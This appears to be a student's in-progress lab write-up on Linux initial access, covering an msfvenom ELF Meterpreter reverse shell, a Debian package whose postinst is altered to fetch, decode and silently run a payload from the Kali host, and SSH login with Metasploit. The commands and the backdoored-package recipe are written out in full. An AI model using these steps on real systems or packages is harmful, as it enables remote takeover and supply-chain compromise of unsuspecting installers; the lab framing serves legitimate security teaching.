# Week 10 - Initial Access on Linux

## Overview

This lab focuses on three Linux initial-access methods: executing an ELF Meterpreter payload, modifying a Debian package's installation script, and logging in through SSH with valid credentials. I also compare Linux Meterpreter enumeration commands with the Windows commands used in earlier labs. All work is limited to my assigned SEC-335 container and Kali VM.

> **Lab status:** In progress. Replace `[RECORD RESULT]` and screenshot placeholders with evidence from the actual lab. Commands marked `<...>` require values from my own environment.

## Lab Environment

| Component | Configuration |
| --- | --- |
| Attacker / C2 | Kali Linux |
| Linux target | Assigned `ws-XX` container — `[RECORD HOSTNAME]` |
| Private networking | EasyTier |
| Example Kali EasyTier IP | `192.168.77.60` — verify before using |
| Example lab server IP | `192.168.77.50` — verify before using |
| C2 listening port | `<C2_PORT>` — select an unused port and use it consistently |
| Tools | OpenSSH, EasyTier, `msfvenom`, Metasploit, Python HTTP server, `dpkg-deb` |

---

## Phase 1 - Lab Connection and EasyTier

### 1. Connect to the assigned Linux container

**What I did:** I connected to my assigned container using the lab-provided SSH address, port, and course account. I verified its hostname and current user before changing any settings.

```bash
ssh -p <SSH_PORT> <USERNAME>@<LAB_HOST>
hostname
id
```

**Screenshot 1 — Initial login:** `[INSERT: SSH login showing hostname and id]`

### 2. Install and check EasyTier

**What I did:** I installed EasyTier on the assigned Linux container using the installation command provided in the lab instructions.

```bash
curl -fsSL 'https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true' | sudo bash -s install
```

Before changing the service, I checked its installed unit names. This avoids assuming that `easytier@default.service` or `easytier@.service` is the active unit.

```bash
systemctl list-unit-files | grep -i easytier
systemctl list-units --all | grep -i easytier
```

For an existing `easytier@.service` unit, I can stop or disable the running **instance** shown in the output. The old instructions included `systemctl remove`, but that is not a valid systemctl command. Removing the old unit *file*, if necessary, is a separate filesystem operation and should only be done after verifying its path.

**What I did next:** I downloaded the service file assigned to me in the course instructions, verified its local filename, and installed it as `easytier.service`.

```bash
ls -l *easytier*.service
sudo cp <DOWNLOADED_SERVICE_FILE>.service /etc/systemd/system/easytier.service
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service --no-pager
```

If `enable` or `start` fails, I will check the exact error rather than repeating the command:

```bash
sudo journalctl -u easytier.service -n 50 --no-pager
```

**What this shows:** EasyTier places my container and Kali machine on the same private lab network. I verified the peer list and connected IP addresses rather than assuming the example addresses are my own.

```bash
sudo easytier-cli peer
ip -br addr
```

**Screenshot 2 — EasyTier peers:** `[INSERT: systemctl status and peer table showing the expected lab devices]`

### 3. Check SSH on Kali

**What I did:** I checked whether an SSH server was available on Kali.

```bash
ps -ef | grep '[s]shd'
```

If missing, the course instructions provide:

```bash
sudo apt update
sudo apt install openssh-server
sudo systemctl enable ssh
sudo systemctl start ssh
sudo systemctl status ssh --no-pager
```

Finally, I checked connectivity to the assigned container over EasyTier:

```bash
ping -c 3 <TARGET_EASYTIER_IP>
nc -vz <TARGET_EASYTIER_IP> <SSH_PORT>
```

**Screenshot 3 — Network verification:** `[INSERT: Kali and target connectivity, or SSH service status]`

---

## Phase 2 - Linux ELF Backdoor and Meterpreter Enumeration

### 1. Generate the ELF file

**What I did:** I used `msfvenom` on Kali to generate a Linux x64 Meterpreter reverse TCP executable. The format is `elf` rather than the `exe` format used in earlier Windows exercises.

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<KALI_EASYTIER_IP> LPORT=<C2_PORT> -f elf -o backdoor
file backdoor
ls -lh backdoor
```

| Argument | Meaning |
| --- | --- |
| `linux/x64/meterpreter/reverse_tcp` | Linux Meterpreter reverse TCP payload |
| `LHOST` | Kali's IP reachable from the target (not necessarily its other interface IP) |
| `LPORT` | Selected listening port; must match the handler |
| `-f elf` | Linux executable output format |
| `-o backdoor` | Output file |

**Screenshot 4 — Payload creation:** `[INSERT: msfvenom output and file identification]`

### 2. Configure the listener and serve the file

**What I did:** I started a Metasploit handler on Kali using the same payload, IP, and port selected when generating the ELF file. The following commands are run at the `msf6 >` prompt, **not** in the Linux shell.

```text
msfconsole
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST <KALI_EASYTIER_IP>
set LPORT <C2_PORT>
show options
run
```

In another Kali terminal, I served the directory containing the generated ELF file:

```bash
cd <DIRECTORY_CONTAINING_BACKDOOR>
python3 -m http.server 8000 --bind 0.0.0.0
```

On **my assigned container only**, I downloaded and executed the test file:

```bash
curl -f http://<KALI_EASYTIER_IP>:8000/backdoor -o /tmp/backdoor
chmod +x /tmp/backdoor
/tmp/backdoor
```

`8000` is the **download server port**, while `<C2_PORT>` is the **reverse connection port**. They serve different purposes and do not need to be the same.

If the callback does not arrive, I will first confirm connectivity and that the payload and handler use the same IP, port, and payload type. A successful download alone does not confirm a Meterpreter session.

### 3. Verify Meterpreter access

**What I did:** The assignment requires showing `hostname` running through the Metasploit session. After connecting, I can open a system shell from Meterpreter, run `hostname`, and return to Meterpreter.

```text
meterpreter > shell
$ hostname
$ exit
```

**Result:** `[RECORD THE ACTUAL HOSTNAME AND SESSION STATUS]`

**Screenshot 5 — REQUIRED, hostname:** `[INSERT: open Metasploit session and hostname output from target]`

### 4. Test six enumeration commands

**What I did:** I tested six Meterpreter commands to see which Windows commands also work in my Linux session. The table below lists proposed commands; I will only mark results after testing them.

| Meterpreter command | Worked on Linux? | What happened |
| --- | --- | --- |
| `sysinfo` | `[Y/N]` | `[RECORD RESULT]` |
| `getuid` | `[Y/N]` | `[RECORD RESULT]` |
| `getpid` | `[Y/N]` | `[RECORD RESULT]` |
| `ps` | `[Y/N]` | `[RECORD RESULT]` |
| `ipconfig` | `[Y/N]` | `[RECORD RESULT]` |
| `shell` | `[Y/N]` | `[RECORD RESULT]` |

**What this demonstrates:** Meterpreter features differ by payload and operating system. I will record actual errors or limitations rather than assuming Linux supports every Windows command.

**Screenshot 6 — Enumeration:** `[INSERT: tested Meterpreter commands and their output]`

---

## Phase 3 - Modify a Debian Package

### 1. Obtain and extract a legitimate package

**What I did:** I obtained a legitimate `.deb` package from its project's download source. The instructor uses `waveterm-linux-amd64-0.14.5.deb` as an example; the filename below must match the file I actually downloaded.

```bash
ls -lh *.deb
dpkg-deb --info waveterm-linux-amd64-0.14.5.deb
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/DEBIAN
ls -la
```

**What this shows:** `dpkg-deb -R` extracts package content and control files. The `DEBIAN` directory may contain maintainer scripts such as `postinst`, which can run during installation. `postinst` is not guaranteed to be present in every package.

**Screenshot 7 — Extraction:** `[INSERT: package metadata and DEBIAN directory contents]`

### 2. Inspect the `postinst` script

**What I did:** I checked whether the package already had a post-installation script and opened it for examination.

```bash
ls -l postinst
nano postinst
```

**What this demonstrates:** Debian packages can run installation-time scripts, often with administrative privileges when installed with `sudo dpkg -i`. The course exercise modifies this step so a laboratory callback runs during installation. The actual added line and the results must be documented after testing; an empty or missing `postinst` requires creating a correctly formatted, executable shell script rather than assuming a script exists.

**Screenshot 8 — Installation script:** `[INSERT: DEBIAN/postinst showing the actual changes made in the lab]`

### 3. Stage the lab file and prepare the package

**What I did:** The instructor's example stages an encoded version of the Linux ELF file from Kali. Encoding changes how it is transferred, not what the executable does. The command below is run on Kali from the directory containing the previously generated `backdoor` file.

```bash
base64 backdoor > y.b
python3 -m http.server 4000 --bind 0.0.0.0
```

The original lab instructions use a command in `postinst` that retrieves and decodes `y.b` into `/dev/shm/runrun` and runs it. For the course-controlled test, the command is:

```bash
curl -fsS http://<KALI_EASYTIER_IP>:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 &
```

I must replace `<KALI_EASYTIER_IP>` before inserting it. I will place the command **before any final `exit 0`** in the existing `postinst` script so it is not skipped. If the package has no `postinst`, I must create a valid shell script beginning with `#!/bin/sh`, then make it executable:

```bash
chmod 755 postinst
head -n 2 postinst
```

I will confirm that my target can reach the HTTP server and inspect the actual file contents before testing. Because the command backgrounds the program and silences its output, a failed download may not generate an obvious installation error. The downloaded file and handler must match the ELF payload created earlier.

**Important correction:** `/dev/shm` is memory-backed storage, but files placed there are still visible to filesystem searches while they exist. This is **not** equivalent to a truly fileless payload.

### 4. Back up and rebuild the package

**What I did:** After saving my modified installation script, I returned to the parent directory, preserved the original package, rebuilt the modified version, and checked its metadata.

```bash
cd ../..
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
dpkg-deb -b waveterm-linux-amd64-0.14.5
dpkg-deb --info waveterm-linux-amd64-0.14.5.deb
dpkg-deb --ctrl-tarfile waveterm-linux-amd64-0.14.5.deb | tar -tvf -
```

If the rebuilt package is named differently, I will use the actual generated filename for the install command.

**Screenshot 9 — Rebuild:** `[INSERT: rebuilt package and metadata check]`

### 5. Install and verify

**What I did:** I tested the modified package on my assigned container while monitoring the C2 handler configured for the ELF payload. I used the actual rebuilt package filename:

```bash
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb
```

**Result:** `[RECORD WHETHER INSTALLATION COMPLETED, WHETHER A CALLBACK ARRIVED, AND ANY ERROR OUTPUT]`

**Screenshot 10 — Package installation:** `[INSERT: dpkg installation output]`

**Screenshot 11 — C2 result:** `[INSERT: actual callback/session result]`

**Required video evidence:** `[INSERT LINK TO VIDEO SHOWING THE .deb INSTALLATION AND C2 CALLBACK]`

### 6. Clean up the test file

**What I did:** I removed the temporary test executable from the memory-backed filesystem after testing.

```bash
sudo rm -f /dev/shm/runrun
```

---

## Phase 4 - SSH Access with Known Credentials

### 1. Identify the assigned SSH service

**What I did:** I verified that the SSH port of my assigned container was reachable from Kali before testing the course-authorized credentials.

```bash
nc -vz <TARGET_EASYTIER_IP> <TARGET_SSH_PORT>
```

**What this shows:** A successful TCP connection means the SSH port is reachable; it does not prove that a username and password are valid.

### 2. Configure Metasploit's SSH login module

**What I did:** I loaded the module and checked its options. All `use`, `set`, `show options`, and `run` lines below are entered **inside Metasploit**.

```text
msfconsole
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS <TARGET_EASYTIER_IP>
set RPORT <TARGET_SSH_PORT>
set USERNAME <ASSIGNED_COURSE_USERNAME>
set PASSWORD <COURSE_PASSWORD>
show options
run
```

I used only my assigned container and credentials provided for the course. I have not published the shared course password in this public wiki.

**Screenshot 12 — SSH module:** `[INSERT: Metasploit module options; redact password if visible]`

### 3. Check the session

**What I did:** I checked whether Metasploit opened a session using the supplied SSH credentials.

```text
sessions
```

**Result:** `[RECORD SESSION ID, TARGET, AND WHETHER AUTHENTICATION SUCCEEDED]`

**Screenshot 13 — REQUIRED, sessions:** `[INSERT: Metasploit sessions output]`

**What this demonstrates:** Initial access can result from valid credentials, even without exploiting a software vulnerability. This lab simulates that situation with an authorized account.

---

## Phase 5 - Verification and Cleanup

### Evidence checklist

| Requirement | Evidence | Result |
| --- | --- | --- |
| EasyTier peer connectivity | Screenshot 2 | `[PASS / NOT YET]` |
| ELF Meterpreter session and `hostname` | Screenshot 5 | `[PASS / NOT YET]` |
| Six Linux Meterpreter commands | Table and Screenshot 6 | `[PASS / NOT YET]` |
| Debian package extract and rebuild | Screenshots 7–9 | `[PASS / NOT YET]` |
| Debian package installation and callback | Screenshots 10–11 and video | `[PASS / NOT YET]` |
| SSH login module and session | Screenshots 12–13 | `[PASS / NOT YET]` |

### Cleanup

**What I did:** After testing, I removed temporary files, ended lab sessions, and restored the clean package where applicable. I checked running processes to confirm no unnecessary lab executables remained.

```bash
rm -f /tmp/backdoor
sudo rm -f /dev/shm/runrun
ps -ef | grep -E '[b]ackdoor|[r]unrun'
```

If restoring the original `.deb`, I copied the backed-up file to a name ending in `.deb` before reinstalling it:

```bash
cp waveterm-linux-amd64-0.14.5.deb.bk waveterm-clean.deb
sudo dpkg -i waveterm-clean.deb
```

In Metasploit, I will stop only the listeners and sessions I created for this exercise rather than indiscriminately terminating unrelated sessions.

**Screenshot 14 — Cleanup:** `[INSERT: cleanup and final verification, if required]`

---

## Conclusion

This lab explores three different routes to initial access on Linux. Generating an ELF payload highlights the difference between Linux and Windows executable formats and shows how a Meterpreter connection depends on correct network and handler settings. Examining and rebuilding a Debian package demonstrates why installation scripts must be treated as privileged code and why software distribution integrity matters. Finally, testing SSH credentials shows that a valid account can provide access without a software vulnerability.

The main takeaway is that successful initial access depends on more than running a command: the target address, listening ports, operating-system format, file permissions, package behavior, and authentication settings all need to match the environment. I will finish this section with the real output and screenshots from my assigned container rather than reporting unverified results.
